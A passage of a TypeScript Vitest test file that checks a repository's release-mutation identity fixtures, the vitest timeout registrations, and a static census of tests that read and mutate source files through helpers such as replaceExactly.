    expect(crossGenerationMutationProblems(swappedTagIdentityBindings)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/release mutation hybrid current source must retain exact SHA-256/),
        expect.stringMatching(/release mutation hybrid current matrix slice must retain exact SHA-256/),
        expect.stringMatching(
          /release mutation hybrid shared primary matcher 2392196b.*exact closed iterable\/runtime topology for 3 frozen root/
        )
      ])
    );

    const mutationMatchCountBodyDrift = replaceExactly(
      matrixSource,
      "    count++;\n    offset = match + needle.length;",
      "    count += 2;\n    offset = match + needle.length;"
    );
    expect(historicalMutationProblems(mutationMatchCountBodyDrift)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/release mutation hybrid current source must retain exact SHA-256/),
        expect.stringMatching(/release mutation hybrid pinned mutationMatchCount AST node must retain exact SHA-256/)
      ])
    );

    const mutationMatchCountShadow = `${matrixSource}\nfunction mutationMatchCountShadow(): void {\n  const mutationMatchCount = () => 0;\n  void mutationMatchCount;\n}\n`;
    expect(historicalMutationProblems(mutationMatchCountShadow)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(
          /release mutation hybrid mutationMatchCount binding must have one top-level declaration and no runtime shadows; found 1\/1/
        )
      ])
    );

    const mutationMatchCountAlias = `${matrixSource}\nconst mutationCounterAlias = mutationMatchCount;\nvoid mutationCounterAlias;\n`;
    expect(historicalMutationProblems(mutationMatchCountAlias)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(
          /release mutation hybrid mutationMatchCount must have no aliases; found 1 alias initializer/
        )
      ])
    );

    const mutationMatchCountWrite = `${matrixSource}\nmutationMatchCount = (_source: string, _needle: string) => 0;\n`;
    expect(historicalMutationProblems(mutationMatchCountWrite)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(
          /release mutation hybrid mutationMatchCount binding must never be reassigned; found 1 write/
        )
      ])
    );

    const mutationMatchCountIndirect = `${matrixSource}\nvoid [mutationMatchCount];\n`;
    expect(historicalMutationProblems(mutationMatchCountIndirect)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(
          /release mutation hybrid mutationMatchCount may only be called directly with two arguments; found 1 other reference/
        )
      ])
    );

    const duplicateTopLevelKey = replaceExactly(
      fixtureBefore,
      '"schemaVersion": 2,',
      '"schemaVersion": 2,\n  "schemaVersion": 2,'
    );
    const duplicateKeyProblems = historicalFixtureMutationProblems(duplicateTopLevelKey);
    expect(duplicateKeyProblems).toEqual([
      expect.stringMatching(/duplicate JSON key schemaVersion/),
      expect.stringMatching(/release mutation identity fixture must remain byte-exact SHA-256/)
    ]);

    const referencedDeclarationDrift = replaceExactly(
      matrixSource,
      'echo "::error::Published stable release $TAG did not become GitHub',
      'echo "::error::Published stable release $TAG did not become GitHubz'
    );
    const beforeSourceCatalogueDrift = preparedAudit.telemetry();
    expect(historicalMutationProblems(referencedDeclarationDrift)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/manifest source row 4 disagrees with the exact reviewed catalogue identity/)
      ])
    );
    const afterSourceCatalogueDrift = preparedAudit.telemetry();
    expect(afterSourceCatalogueDrift.sourceCatalogueBypasses).toBe(
      beforeSourceCatalogueDrift.sourceCatalogueBypasses + 1
    );
    expect(afterSourceCatalogueDrift.materializedGraphReuses).toBe(beforeSourceCatalogueDrift.materializedGraphReuses);

    // The frozen Registry-step and npm-contract primary invocations are directional
    // ordered pairs, not unordered bags: each mutated slot and clean companion stay exact.
    const releaseOracleCompanionControl = JSON.parse(fixtureBefore) as MutableIdentityControlManifest;
    const registryStepRunCheck = identityControlCheck(releaseOracleCompanionControl, "registry.step.run");
    const registryStepIntegrityCheck = identityControlCheck(releaseOracleCompanionControl, "registry.step.integrity");
    const npmContractReleaseCheck = identityControlCheck(releaseOracleCompanionControl, "npm.contract.release");
    const npmContractIntegrityCheck = identityControlCheck(releaseOracleCompanionControl, "npm.contract.integrity");
    expect(registryStepRunCheck.invoke.inputs.arguments).toEqual([
      { kind: "mutant", slot: "run" },
      { id: "script.release-integrity", kind: "source", slot: "integrity" }
    ]);
    expect(registryStepIntegrityCheck.invoke.inputs.arguments).toEqual([
      { id: "workflow.registry-publish-step", kind: "source", slot: "run" },
      { kind: "mutant", slot: "integrity" }
    ]);
    expect(npmContractReleaseCheck.invoke.inputs.arguments).toEqual([
      { kind: "mutant", slot: "release" },
      { id: "script.release-integrity", kind: "source", slot: "integrity" }
    ]);
    expect(npmContractIntegrityCheck.invoke.inputs.arguments).toEqual([
      { id: "fixture.release-workflow", kind: "source", slot: "release" },
      { kind: "mutant", slot: "integrity" }
    ]);

    // NEGATIVE control: swapping every companion order must fail all four closed
    // invocation signatures even though every individual source identity remains.
    registryStepRunCheck.invoke.inputs.arguments.reverse();
    registryStepIntegrityCheck.invoke.inputs.arguments.reverse();
    npmContractReleaseCheck.invoke.inputs.arguments.reverse();
    npmContractIntegrityCheck.invoke.inputs.arguments.reverse();
    expect(historicalFixtureMutationProblems(JSON.stringify(releaseOracleCompanionControl))).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/release mutation identity fixture must remain byte-exact SHA-256/),
        expect.stringMatching(/inputs\.arguments disagree with the exact registry\.step\.run detector signature/),
        expect.stringMatching(/inputs\.arguments disagree with the exact registry\.step\.integrity detector signature/),
        expect.stringMatching(/inputs\.arguments disagree with the exact npm\.contract\.release detector signature/),
        expect.stringMatching(/inputs\.arguments disagree with the exact npm\.contract\.integrity detector signature/)
      ])
    );

    const tampered = JSON.parse(fixtureBefore) as MutableIdentityControlManifest;
    const contentBoundSource = tampered.sources.find((source) => source.id === "fragment.npm-provenance-audit-command");
    if (contentBoundSource === undefined) throw new Error("release identity fixture has no retained content source");
    const unrelatedSource = tampered.sources[1];
    if (unrelatedSource === undefined) throw new Error("release identity fixture has no unrelated source identity");
    const firstMutation = firstIdentityEntry(tampered.mutations, "mutation identities");
    const dependencySplitMutation = tampered.mutations.find((mutation) => mutation.id === "release.m038");
    if (dependencySplitMutation === undefined) throw new Error("release identity fixture has no release.m038");
    const firstCase = firstIdentityEntry(tampered.cases, "case identities");
    const firstCheck = firstIdentityEntry(firstCase.checks, "case checks");
    contentBoundSource.contentSha256 = "0".repeat(64);
    firstMutation.expressions.needle.raw += " /* manifest raw-expression drift */";
    firstMutation.expressions.needle.resolved += "\n# resolved-needle drift";
    firstMutation.expressions.source.resolved = unrelatedSource.id;
    dependencySplitMutation.replacementDependency = "release.m037";
    firstCheck.invoke.kind = "release.poll";
    firstCheck.invoke.inputs.callee = "unreviewedDetector";
    firstCheck.expectation.regex = "workflow.schema.unreviewed-regex";
    const tamperProblems = historicalFixtureMutationProblems(JSON.stringify(tampered));
    expect(tamperProblems).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/release mutation identity fixture must remain byte-exact SHA-256/),
        expect.stringMatching(/release mutation hybrid dependency edge release\.m037->release\.m038 crosses/),
        expect.stringMatching(
          /manifest source fragment\.npm-provenance-audit-command semanticFingerprint must be sha256:/
        ),
        expect.stringMatching(/manifest mutation release\.m001 resolved source must equal workflow\.release-raw/),
        expect.stringMatching(/manifest mutation release\.m001 semanticFingerprint must be sha256:/),
        expect.stringMatching(/manifest mutation release\.m038 semanticFingerprint must be sha256:/),
        expect.stringMatching(/manifest case release\.case\.m001 semanticFingerprint must be sha256:/),
        expect.stringMatching(/baseline must equal release\.poll mutant source fixture\.release-workflow/),
        expect.stringMatching(/inputs\.callee must be releasePollProblems/),
        expect.stringMatching(/inputs\.arguments disagree with the exact release\.poll detector signature/),
        expect.stringMatching(/uses an unknown named-regex identity/)
      ])
    );

    // Prepared execution is order-independent and returns fresh diagnostics on every call.
    const secondRepeatedProblems = historicalMutationProblems(outsideSliceCommentDrift);
    expect(secondRepeatedProblems).toEqual(stableRepeatedProblems);
    firstRepeatedProblems.push("caller-owned sentinel");
    expect(secondRepeatedProblems).toEqual(stableRepeatedProblems);
    expect(secondRepeatedProblems).toEqual(
      diagnosticMultisetDifference(
        releaseMutationIdentityAuditProblems(outsideSliceCommentDrift, fixtureBefore),
        historicalBaselineProblems
      )
    );
    const finalHistoricalTelemetry = preparedAudit.telemetry();
    expect(finalHistoricalTelemetry.fixturePreparations).toBe(1);
    expect(finalHistoricalTelemetry.sourceCatalogueBypasses).toBeGreaterThan(0);
  }, 720_000);

  it("every *-invariant.test.ts file has NEGATIVE control OR explicit exempt marker", async () => {
    // Budget note (v4 PR A): this census walks every invariant file plus the 28-file helper census;
    // it measures ~16s locally and exceeded the old 60s ceiling on a 2-vCPU hosted runner once the
    // previously short-circuiting docs-consistency and release-integrity blocks ran to completion
    // (suite test time 439s -> 823s). Keep a finite 180s breaker instead of dropping coverage.
    const focusTimeoutSource = await fs.readFile(path.join(repoRoot, FOCUS_TIMEOUT_FILENAME), "utf8");
    const focusTimeoutProblems = focusTimeoutRegistrationProblems(focusTimeoutSource);
    expect(focusTimeoutProblems, focusTimeoutProblems.join("\n")).toEqual([]);

    const exactHookRegistration = "  beforeAll(async () => {}, 45_000);";
    const exactTestRegistrations = FOCUS_TIMEOUT_TEST_REGISTRATIONS.map(
      (registration) => `  it(${JSON.stringify(registration.title)}, async () => {}, ${registration.timeout});`
    );
    const exactSource = [
      'import { beforeAll, describe, it } from "vitest";',
      `describe(${JSON.stringify(FOCUS_TIMEOUT_SUITE_TITLE)}, () => {`,
      exactHookRegistration,
      ...exactTestRegistrations,
      "});"
    ].join("\n");
    expect(focusTimeoutRegistrationProblems(exactSource)).toEqual([]);

    const inheritedTimeout = replaceExactly(exactSource, exactHookRegistration, "  beforeAll(async () => {}, 15_000);");
    const underBufferedTimeout = replaceExactly(
      exactSource,
      exactHookRegistration,
      "  beforeAll(async () => {}, 30_000);"
    );
    const missingTimeout = replaceExactly(exactSource, exactHookRegistration, "  beforeAll(async () => {});");
    const raisedTimeout = replaceExactly(exactSource, exactHookRegistration, "  beforeAll(async () => {}, 45_001);");
    const synchronousCallback = replaceExactly(exactSource, "beforeAll(async () =>", "beforeAll(() =>");
    const registrationAfterReturn = replaceExactly(
      exactSource,
      exactHookRegistration,
      `  return;\n${exactHookRegistration}`
    );
    const eagerPrefixArgument = replaceExactly(
      exactSource,
      exactHookRegistration,
      `  (() => { throw new Error("abort collection"); })();\n${exactHookRegistration}`
    );
    for (const candidate of [
      inheritedTimeout,
      underBufferedTimeout,
      missingTimeout,
      raisedTimeout,
      synchronousCallback,
      registrationAfterReturn,
      eagerPrefixArgument
    ]) {
      expect(focusTimeoutRegistrationProblems(candidate)).toContain(FOCUS_TIMEOUT_REGISTRATION_PROBLEM);
    }

    for (const [index, registration] of FOCUS_TIMEOUT_TEST_REGISTRATIONS.entries()) {
      const exactTestRegistration = exactTestRegistrations[index];
      if (exactTestRegistration === undefined) {
        throw new Error(`missing exact focus-timeout test ${registration.title}`);
      }
      const testProblem = focusTimeoutTestProblem(registration);
      for (const candidateRegistration of [
        `  it(${JSON.stringify(registration.title)}, async () => {}, ${registration.lowerTimeout});`,
        `  it(${JSON.stringify(registration.title)}, async () => {});`,
        `  it(${JSON.stringify(registration.title)}, async () => {}, ${registration.raisedTimeout});`,
        `  it(${JSON.stringify(registration.title)}, () => {}, ${registration.timeout});`
      ]) {
        const candidate = replaceExactly(exactSource, exactTestRegistration, candidateRegistration);
        expect(focusTimeoutRegistrationProblems(candidate)).toContain(testProblem);
      }
      const unreachable = replaceExactly(exactSource, exactTestRegistration, `  return;\n${exactTestRegistration}`);
      expect(focusTimeoutRegistrationProblems(unreachable)).toContain(testProblem);
      const eagerPrefix = replaceExactly(
        exactSource,
        exactTestRegistration,
        `  (() => { throw new Error("abort collection"); })();\n${exactTestRegistration}`
      );
      expect(focusTimeoutRegistrationProblems(eagerPrefix)).toContain(testProblem);
    }

    const aliasedBeforeAll = replaceExactly(
      exactSource,
      'import { beforeAll, describe, it } from "vitest";',
      'import { beforeAll as authenticBeforeAll, describe, it } from "vitest";\nconst beforeAll = authenticBeforeAll;'
    );
    expect(focusTimeoutRegistrationProblems(aliasedBeforeAll)).toContain(
      `${FOCUS_TIMEOUT_FILENAME} must bind beforeAll through one direct unaliased runtime vitest named import ` +
        "and no competing runtime bindings; found direct 0, competing 1"
    );

    const shadowedBeforeAll = replaceExactly(
      exactSource,
      "\n});",
      "\n  function beforeAll(..._args: unknown[]): void {}\n});"
    );
    expect(focusTimeoutRegistrationProblems(shadowedBeforeAll)).toContain(
      `${FOCUS_TIMEOUT_FILENAME} must bind beforeAll through one direct unaliased runtime vitest named import ` +
        "and no competing runtime bindings; found direct 1, competing 1"
    );

    const aliasedDescribe = replaceExactly(
      exactSource,
      'import { beforeAll, describe, it } from "vitest";',
      'import { beforeAll, describe as authenticDescribe, it } from "vitest";\nconst describe = authenticDescribe;'
    );
    expect(focusTimeoutRegistrationProblems(aliasedDescribe)).toContain(
      `${FOCUS_TIMEOUT_FILENAME} must bind describe through one direct unaliased runtime vitest named import ` +
        "and no competing runtime bindings; found direct 0, competing 1"
    );

    const shadowedDescribe = `${exactSource}\nfunction describe(..._args: unknown[]): void {}`;
    expect(focusTimeoutRegistrationProblems(shadowedDescribe)).toContain(
      `${FOCUS_TIMEOUT_FILENAME} must bind describe through one direct unaliased runtime vitest named import ` +
        "and no competing runtime bindings; found direct 1, competing 1"
    );

    const aliasedIt = replaceExactly(
      exactSource,
      'import { beforeAll, describe, it } from "vitest";',
      'import { beforeAll, describe, it as authenticIt } from "vitest";\nconst it = authenticIt;'
    );
    expect(focusTimeoutRegistrationProblems(aliasedIt)).toContain(
      `${FOCUS_TIMEOUT_FILENAME} must bind it through one direct unaliased runtime vitest named import ` +
        "and no competing runtime bindings; found direct 0, competing 1"
    );

    const shadowedIt = replaceExactly(exactSource, "\n});", "\n  function it(..._args: unknown[]): void {}\n});");
    expect(focusTimeoutRegistrationProblems(shadowedIt)).toContain(
      `${FOCUS_TIMEOUT_FILENAME} must bind it through one direct unaliased runtime vitest named import ` +
        "and no competing runtime bindings; found direct 1, competing 1"
    );

    const completeSet = new Set<string>(EXPECTED_STRUCTURAL_FILES);
    const missingReleaseIntegrity = new Set(completeSet);
    missingReleaseIntegrity.delete("release-integrity.test.ts");
    expect(() => assertStructuralFileMembership(completeSet)).not.toThrow();
    expect(() => assertStructuralFileMembership(missingReleaseIntegrity)).toThrow(
      /structural invariant census mismatch \(missing: release-integrity\.test\.ts\)/
    );
    const oneForOneSwap = new Set(completeSet);
    oneForOneSwap.delete("abs-path-leak-invariant.test.ts");
    oneForOneSwap.add("replacement-invariant.test.ts");
    expect(() => assertStructuralFileMembership(oneForOneSwap)).toThrow(
      /missing: abs-path-leak-invariant\.test\.ts; unexpected: replacement-invariant\.test\.ts/
    );

    const sourceOracleClassFixture = [
      'import { readFileSync } from "node:fs";',
      'import { replaceExactly } from "./helpers/exact-source-mutation.js";',
      'const source = readFileSync(new URL("../src/server.ts", import.meta.url), "utf8");',
      'replaceExactly(source, "old", "new");'
    ].join("\n");
    const sourceOracleFacts = sourceReaderCandidateFacts("future-source-oracle.test.ts", sourceOracleClassFixture);
    expect(sourceOracleFacts).toMatchObject({ candidateReads: 1 });
    expect(sourceOracleFacts.candidateReadSha256).toMatch(/^[a-f0-9]{64}$/u);
    const readOnlyClassFacts = sourceReaderCandidateFacts(
      "read-only.test.ts",
      'import { readFileSync } from "node:fs"; readFileSync("src/server.ts", "utf8");'
    );
    expect(readOnlyClassFacts).toMatchObject({ candidateReads: 1 });
    const mutationOnlyClassFacts = sourceReaderCandidateFacts(
      "mutation-only.test.ts",
      'import { replaceExactly } from "./helpers/exact-source-mutation.js"; replaceExactly(source, "old", "new");'
    );
    expect(mutationOnlyClassFacts).toMatchObject({ candidateReads: 0 });
    const forgedReaderClassFacts = sourceReaderCandidateFacts(
      "forged-reader.test.ts",
      'const readFileSync = () => "source"; readFileSync("src/server.ts", "utf8").replace("old", "new");'
    );
    expect(forgedReaderClassFacts).toMatchObject({ candidateReads: 0 });
    const staticPathAliasFacts = sourceReaderCandidateFacts(
      "path-alias-source-oracle.test.ts",
      [
        'import path from "node:path";',
        'import { readFileSync } from "node:fs";',
        'const sourcePath = path.join("src", "server.ts");',
        "const read = readFileSync;",
        'read(sourcePath, "utf8");'
      ].join("\n")
    );
    expect(staticPathAliasFacts).toMatchObject({ candidateReads: 1 });
    const concatenatedPathAliasFacts = sourceReaderCandidateFacts(
      "concatenated-path-source-oracle.test.ts",
      [
        'import { readFileSync } from "node:fs";',
        'const sourcePath = "../src/" + "server.ts";',
        'readFileSync(sourcePath, "utf8");'
      ].join("\n")
    );
    expect(concatenatedPathAliasFacts).toMatchObject({ candidateReads: 1 });
    const templatePathFacts = sourceReaderCandidateFacts(
      "template-path-source-oracle.test.ts",
      [
        'import { readFileSync } from "node:fs";',
        'const name = "server";',
        "readFileSync(new URL(`../src/$" + '{name}.ts`, import.meta.url), "utf8");'
      ].join("\n")
    );
    expect(templatePathFacts).toMatchObject({ candidateReads: 1 });
    const mutableReaderAliasFacts = sourceReaderCandidateFacts(
      "mutable-reader-source-oracle.test.ts",
      ['import { readFileSync } from "node:fs";', "let read = readFileSync;", 'read("src/server.ts", "utf8");'].join(
        "\n"
      )
    );
    expect(mutableReaderAliasFacts).toMatchObject({ candidateReads: 1 });
    const assignedReaderAliasFacts = sourceReaderCandidateFacts(
      "assigned-reader-source-oracle.test.ts",
      [
        'import { readFileSync } from "node:fs";',
        "let read: typeof readFileSync;",
        "read = readFileSync;",
        'read("src/server.ts", "utf8");'
      ].join("\n")
    );
    expect(assignedReaderAliasFacts).toMatchObject({ candidateReads: 1 });
    const composedReaderFixtures = [
      [
        "conditional-reader-source-oracle.test.ts",
        'import { readFileSync } from "node:fs"; const read = condition ? readFileSync : fake; ' +
          'read("src/server.ts", "utf8");'
      ],
      [
        "logical-reader-source-oracle.test.ts",
        'import { readFileSync } from "node:fs"; const read = readFileSync || fake; ' + 'read("src/server.ts", "utf8");'
      ],
      [
        "comma-reader-source-oracle.test.ts",
        'import { readFileSync } from "node:fs"; const read = (0, readFileSync); ' + 'read("src/server.ts", "utf8");'
      ],
      [
        "assignment-result-reader-source-oracle.test.ts",
        'import { readFileSync } from "node:fs"; let alias; const read = (alias = readFileSync); ' +
          'read("src/server.ts", "utf8");'
      ],
      [
        "bound-reader-source-oracle.test.ts",
        'import { readFileSync } from "node:fs"; const read = readFileSync.bind(undefined); ' +
          'read("src/server.ts", "utf8");'
      ],
      [
        "partially-bound-reader-source-oracle.test.ts",
        'import { readFileSync } from "node:fs"; ' +
          'const read = readFileSync.bind(undefined, "src/server.ts", "utf8"); read();'
      ],
      [
        "computed-reader-source-oracle.test.ts",
        'import fs from "node:fs"; const method = "readFileSync"; const read = fs[method]; ' +
          'read("src/server.ts", "utf8");'
      ],
      [
        "nested-promises-reader-source-oracle.test.ts",
        'import fs from "node:fs"; const { promises: fsp } = fs; fsp.readFile("src/server.ts", "utf8");'
      ],
      [
        "assigned-destructured-reader-source-oracle.test.ts",
        'import fs from "node:fs"; let read; ({ readFileSync: read } = fs); read("src/server.ts", "utf8");'
      ],
      [
        "nested-destructured-reader-source-oracle.test.ts",
        'import fs from "node:fs"; const { promises: { readFile: read } } = fs; read("src/server.ts", "utf8");'
      ],
      [
        "nested-assigned-reader-source-oracle.test.ts",
        'import fs from "node:fs"; let read; ({ promises: { readFile: read } } = fs); read("src/server.ts", "utf8");'
      ],
      [
        "call-reader-source-oracle.test.ts",
        'import { readFileSync } from "node:fs"; readFileSync.call(undefined, "src/server.ts", "utf8");'
      ],
      [
        "apply-reader-source-oracle.test.ts",
        'import { readFileSync } from "node:fs"; readFileSync.apply(undefined, ["src/server.ts", "utf8"]);'
      ],
      [
        "reflect-apply-reader-source-oracle.test.ts",
        'import { readFileSync } from "node:fs"; Reflect.apply(readFileSync, undefined, ["src/server.ts", "utf8"]);'
      ],
      [
        "get-builtin-module-source-oracle.test.ts",
        'const fs = process.getBuiltinModule("node:fs"); fs.readFileSync("src/server.ts", "utf8");'
      ],
      [
        "aliased-get-builtin-module-source-oracle.test.ts",
        'const load = process.getBuiltinModule.bind(process); const fs = load("node:fs"); ' +
          'fs.readFileSync("src/server.ts", "utf8");'
      ],
      [
        "create-require-source-oracle.test.ts",
        'import { createRequire } from "node:module"; const load = createRequire(import.meta.url); ' +
          'const fs = load("node:fs"); fs.readFileSync("src/server.ts", "utf8");'
      ]
    ] as const;
    for (const [fixtureFilename, fixtureSource] of composedReaderFixtures) {
      expect(sourceReaderCandidateFacts(fixtureFilename, fixtureSource), fixtureFilename).toMatchObject({
        candidateReads: 1
      });
    }
    const dynamicBasenameFacts = sourceReaderCandidateFacts(
      "dynamic-basename-source-oracle.test.ts",
      [
        'import path from "node:path";',
        'import { readFileSync } from "node:fs";',
        'readFileSync(path.join(repoRoot, "src", file), "utf8");'
      ].join("\n")
    );
    expect(dynamicBasenameFacts).toMatchObject({ candidateReads: 1 });
    const conditionalPathFacts = sourceReaderCandidateFacts(
      "conditional-path-source-oracle.test.ts",
      [
        'import { readFileSync } from "node:fs";',
        'readFileSync(condition ? "src/server.ts" : "tests/fixture.ts", "utf8");'
      ].join("\n")
    );
    expect(conditionalPathFacts).toMatchObject({ candidateReads: 1 });
    const shadowedBuiltinAcquisitionFixtures = [
      [
        "shadowed-process-reader.test.ts",
        'const process = { getBuiltinModule: () => ({ readFileSync: () => "safe" }) }; ' +
          'process.getBuiltinModule("node:fs").readFileSync("src/server.ts", "utf8");'
      ],
      [
        "shadowed-create-require-reader.test.ts",
        'const createRequire = () => () => ({ readFileSync: () => "safe" }); ' +
          'createRequire(import.meta.url)("node:fs").readFileSync("src/server.ts", "utf8");'
      ],
      [
        "fake-nested-reader.test.ts",
        'const fs = { promises: { readFile: () => "safe" } }; ' +
          'const { promises: { readFile: read } } = fs; read("src/server.ts", "utf8");'
      ]
    ] as const;
    for (const [fixtureFilename, fixtureSource] of shadowedBuiltinAcquisitionFixtures) {
      expect(sourceReaderCandidateFacts(fixtureFilename, fixtureSource), fixtureFilename).toMatchObject({
        candidateReads: 0
      });
    }
    const nonSourceBoundReaderFacts = sourceReaderCandidateFacts(
      "non-source-bound-reader.test.ts",
      'import { readFileSync } from "node:fs"; ' +
        'const read = readFileSync.bind(undefined, "tests/fixture.ts", "utf8"); read();'
    );
    expect(nonSourceBoundReaderFacts).toMatchObject({ candidateReads: 0 });
    const loopCarriedReaderFacts = sourceReaderCandidateFacts(
      "loop-carried-source-oracle.test.ts",
      [
        'import { readFileSync } from "node:fs";',
        'import path from "node:path";',
        "function files(dir: string): string[] { return enumerate(dir); }",
        'for (const file of files(path.join(repoRoot, "src"))) readFileSync(file, "utf8");'
      ].join("\n")
    );
    expect(loopCarriedReaderFacts).toMatchObject({ candidateReads: 1 });
    const temporaryLoopReaderFacts = sourceReaderCandidateFacts(
      "temporary-loop-reader.test.ts",
      [
        'import { readFileSync } from "node:fs";',
        'import path from "node:path";',
        "function files(dir: string): string[] { return enumerate(dir); }",
        'for (const file of files(path.join(temporaryRoot, "src"))) readFileSync(file, "utf8");'
      ].join("\n")
    );
    expect(temporaryLoopReaderFacts).toMatchObject({ candidateReads: 0 });
    const conservativeSameFileCandidateFacts = sourceReaderCandidateFacts(
      "same-file-source-evidence-candidate.test.ts",
      [
        'import { readFileSync } from "node:fs";',
        'import path from "node:path";',
        'const unused = path.join(repoRoot, "src");',
        'readFileSync("tests/fixture.ts", "utf8");',
        "void unused;"
      ].join("\n")
    );
    // Fail-closed by design: the rooted src evidence and authentic read need
    // not be linked by a complete interprocedural path-flow proof.
    expect(conservativeSameFileCandidateFacts).toMatchObject({ candidateReads: 1 });
    const destructuredReaderAliasFacts = sourceReaderCandidateFacts(
      "destructured-reader-source-oracle.test.ts",
      ['import fs from "node:fs";', "const { readFileSync: read } = fs;", 'read("src/server.ts", "utf8");'].join("\n")
    );
    expect(destructuredReaderAliasFacts).toMatchObject({ candidateReads: 1 });
    const requiredReaderFacts = sourceReaderCandidateFacts(
      "required-reader-source-oracle.test.ts",
      ['const fs = require("node:fs") as typeof import("node:fs");', 'fs.readFileSync("src/server.ts", "utf8");'].join(
        "\n"
      )
    );
    expect(requiredReaderFacts).toMatchObject({ candidateReads: 1 });
    const shadowedRequireFacts = sourceReaderCandidateFacts(
      "shadowed-require-source-oracle.test.ts",
      [
        'const require = (_name: string) => ({ readFileSync: () => "source" });',
        'const fs = require("node:fs");',
        'fs.readFileSync("src/server.ts", "utf8");'
      ].join("\n")
    );
    expect(shadowedRequireFacts).toMatchObject({ candidateReads: 0 });
    const nonSourcePathAliasFacts = sourceReaderCandidateFacts(
      "non-source-path-alias.test.ts",
      [
        'import { readFileSync } from "node:fs";',
        'const sourcePath = "tests/server.test.ts";',
        'readFileSync(sourcePath, "utf8");'
      ].join("\n")
    );
    expect(nonSourcePathAliasFacts).toMatchObject({ candidateReads: 0 });
    const extractedRawMethodFixture = [
      'import { readFileSync } from "node:fs";',
      'const source = readFileSync("src/server.ts", "utf8");',
      "const mutate = source.replace;",
      'mutate.call(source, "old", "new");'
    ].join("\n");
    expect(
      sourceReaderCandidateFacts("extracted-method-source-oracle.test.ts", extractedRawMethodFixture)
    ).toMatchObject({
      candidateReads: 1
    });
    expect(
      repositoryMutationOracleProblems("extracted-method-source-oracle.test.ts", extractedRawMethodFixture)
    ).toEqual(expect.arrayContaining([expect.stringMatching(/unclassified raw \.replace access/)]));

    const completeSourceOracleSet = new Set<string>(EXPECTED_SOURCE_READER_CANDIDATE_FILES);
    expect(() => assertSourceReaderCandidateMembershipSeal(completeSourceOracleSet)).not.toThrow();
    const missingHttpSourceOracle = new Set(completeSourceOracleSet);
    missingHttpSourceOracle.delete("http-transport.test.ts");
    expect(() => assertSourceReaderCandidateMembershipSeal(missingHttpSourceOracle)).toThrow(
      /source-reader candidate census mismatch \(missing: http-transport\.test\.ts; membership sha256:/
    );
    const swappedSourceOracle = new Set(completeSourceOracleSet);
    swappedSourceOracle.delete("embeddings-offline.test.ts");
    swappedSourceOracle.add("future-source-oracle.test.ts");
    expect(() => assertSourceReaderCandidateMembershipSeal(swappedSourceOracle)).toThrow(
      /missing: embeddings-offline\.test\.ts; unexpected: future-source-oracle\.test\.ts; membership sha256:/
    );

    expect(() => replaceExactly("alpha", "missing", "omega")).toThrow(/expected 1 occurrence\(s\), found 0/);
    expect(() => replaceExactly("alpha alpha", "alpha", "omega")).toThrow(/expected 1 occurrence\(s\), found 2/);
    expect(() => replaceAllExactly("alpha", "missing", "omega")).toThrow(/expected 1 occurrence\(s\), found 0/);
    expect(() => replaceExactly("alpha", "", "omega")).toThrow(/must not be empty/);
    expect(() => replaceExactly("alpha", "alpha", "omega", 0)).toThrow(/positive safe integer/);
    expect(() => replaceExactly("alpha", "alpha", "omega", 1.5)).toThrow(/positive safe integer/);
    expect(() => replaceExactly("alpha", "alpha", "alpha")).toThrow(/did not change its source/);
    expect(() => replaceAllExactly("alpha", "alpha", "alpha")).toThrow(/did not change its source/);
    expect(replaceExactly("alpha alpha", "alpha", "omega", 2)).toBe("omega alpha");
    expect(replaceAllExactly("alpha alpha", "alpha", "omega", 2)).toBe("omega omega");
    expect(replaceExactly("left alpha right", "alpha", "$`|$&|$'|$$")).toBe("left left |alpha| right|$ right");
    expect(replaceExactly("alpha", "alpha", "$1|$01|$<name>|$0")).toBe("$1|$01|$<name>|$0");
    expect(() => replaceExactly("alpha", "alpha", "$&")).toThrow(/did not change its source/);
    expect(replaceAllExactly("a-a", "a", "$`|$&|$'", 2)).toBe("|a|-a-a-|a|");
    expect(replaceIntegerAllExactly("7 17 7", 7, "70", 2)).toBe("70 17 70");
    expect(() => replaceIntegerAllExactly("17", 7, "70", 1)).toThrow(/expected 1 bounded occurrence\(s\), found 0/);
    expect(() => replaceIntegerAllExactly("7 7", 7, "70", 1)).toThrow(/expected 1 bounded occurrence\(s\), found 2/);
    expect(() => replaceIntegerAllExactly("7", 7, "7", 1)).toThrow(/did not change its source/);
    expect(
      exactMutationHelperCallCount(
        "fixture.test.ts",
        'replaceExactly("a", "a", "b"); replaceAllExactly("a", "a", "b"); "replaceIntegerAllExactly()";'
      )
    ).toBe(2);
    const exactCallCensusBaseline = exactMutationHelperCallCensus(
      "fixture.test.ts",
      'it("NEGATIVE: exact call", () => { replaceExactly(source, "old", "new"); });'
    );
    const exactCallCensusSameCountSwap = exactMutationHelperCallCensus(
      "fixture.test.ts",
      'it("NEGATIVE: exact call", () => { replaceExactly(source, "other", "new"); });'
    );
    const exactCallCensusDeadRelocation = exactMutationHelperCallCensus(
      "fixture.test.ts",
      'it("NEGATIVE: exact call", () => { if (false) { replaceExactly(source, "old", "new"); } });'
    );
    const exactCallRegistrationAuthority = exactMutationHelperCallCensus(
      "fixture.test.ts",
      'import { it } from "vitest";\nit("NEGATIVE: exact call", () => { replaceExactly(source, "old", "new"); });'
    );
    const forgedCallRegistrationAuthority = exactMutationHelperCallCensus(
      "fixture.test.ts",
      'import { it } from "forged";\nit("NEGATIVE: exact call", () => { replaceExactly(source, "old", "new"); });'
    );
    expect(exactCallCensusBaseline.count).toBe(1);
    expect(exactCallCensusSameCountSwap.count).toBe(1);
    expect(exactCallCensusDeadRelocation.count).toBe(1);
    expect(exactCallCensusSameCountSwap.sha256).not.toBe(exactCallCensusBaseline.sha256);
    expect(exactCallCensusDeadRelocation.sha256).not.toBe(exactCallCensusBaseline.sha256);
    expect(forgedCallRegistrationAuthority.count).toBe(exactCallRegistrationAuthority.count);
    expect(forgedCallRegistrationAuthority.sha256).not.toBe(exactCallRegistrationAuthority.sha256);
    expect(
      duplicateStringEntryKeys([
        ["duplicate.test.ts", 1],
        ["duplicate.test.ts", 2]
      ])
    ).toEqual(["duplicate.test.ts"]);
    expect(entryKeysOutside([["ghost.test.ts", 1]], new Set(["live.test.ts"]))).toEqual(["ghost.test.ts"]);
    expect(
